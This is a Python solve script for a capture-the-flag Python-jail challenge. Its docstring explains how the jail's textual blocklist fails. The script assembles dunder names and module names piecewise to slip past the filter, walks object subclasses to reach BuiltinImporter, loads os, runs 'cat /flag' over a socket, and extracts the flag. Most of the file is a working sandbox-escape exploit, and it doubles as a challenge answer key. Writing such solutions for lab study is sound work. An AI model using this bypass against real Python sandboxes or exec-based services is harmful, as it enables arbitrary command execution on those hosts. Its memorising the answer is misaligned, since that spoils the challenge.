#!/usr/bin/env python3
"""Solution for misc-pyjail-calculator ("paperdesk calculator").

The jail blocks the literal strings `__`, `import`, `open`, `system`, `flag`,
`read`, `popen`, `globals`, `builtins`, `exec`, `eval` and `subprocess` in the
*source text* of the line, then exec()s it with real builtins.

The filter is textual, so the payload builds every forbidden token at runtime:

  * dunder names from '_' + '_' (never the literal `__` in the source),
  * `__import__`/`__builtins__`/`__globals__` split in the middle,
  * the class name `BuiltinImporter` split so the substring `import` never
    appears,
  * the file name from '/fl' + 'ag'.

The chain itself is the usual one: () -> __class__ -> __base__ ->
__subclasses__(), find `_frozen_importlib.BuiltinImporter` (always present,
no import needed), use it to load `os`, and call os.system.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8091]
"""
import argparse
import re
import socket
import sys

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def payload() -> str:
    u = "'_' + '_'"                      # "__" without writing "__"
    return (
        f"u={u};"
        "g=getattr;"
        "subs=g(g(g((),u+'class'+u),u+'base'+u),u+'subclasses'+u)();"
        "bi=[c for c in subs if g(c,u+'name'+u)=='Builtin'+'Imp'+'orter'][0];"
        "o=g(bi,'load_'+'module')('o'+'s');"
        "g(o,'sys'+'tem')('c'+'at /fl'+'ag')"
    )


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8091)
    args = ap.parse_args()

    src = payload()
    print(f"[*] payload is {len(src)} chars, no forbidden literal in the source")
    with socket.create_connection((args.host, args.port), timeout=10) as s:
        s.sendall(src.encode() + b"\n")
        s.settimeout(8)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk

    text = out.decode("utf-8", "replace")
    print(text.strip())
    m = FLAG_RE.search(text)
    if not m:
        print("[-] no flag in the response")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
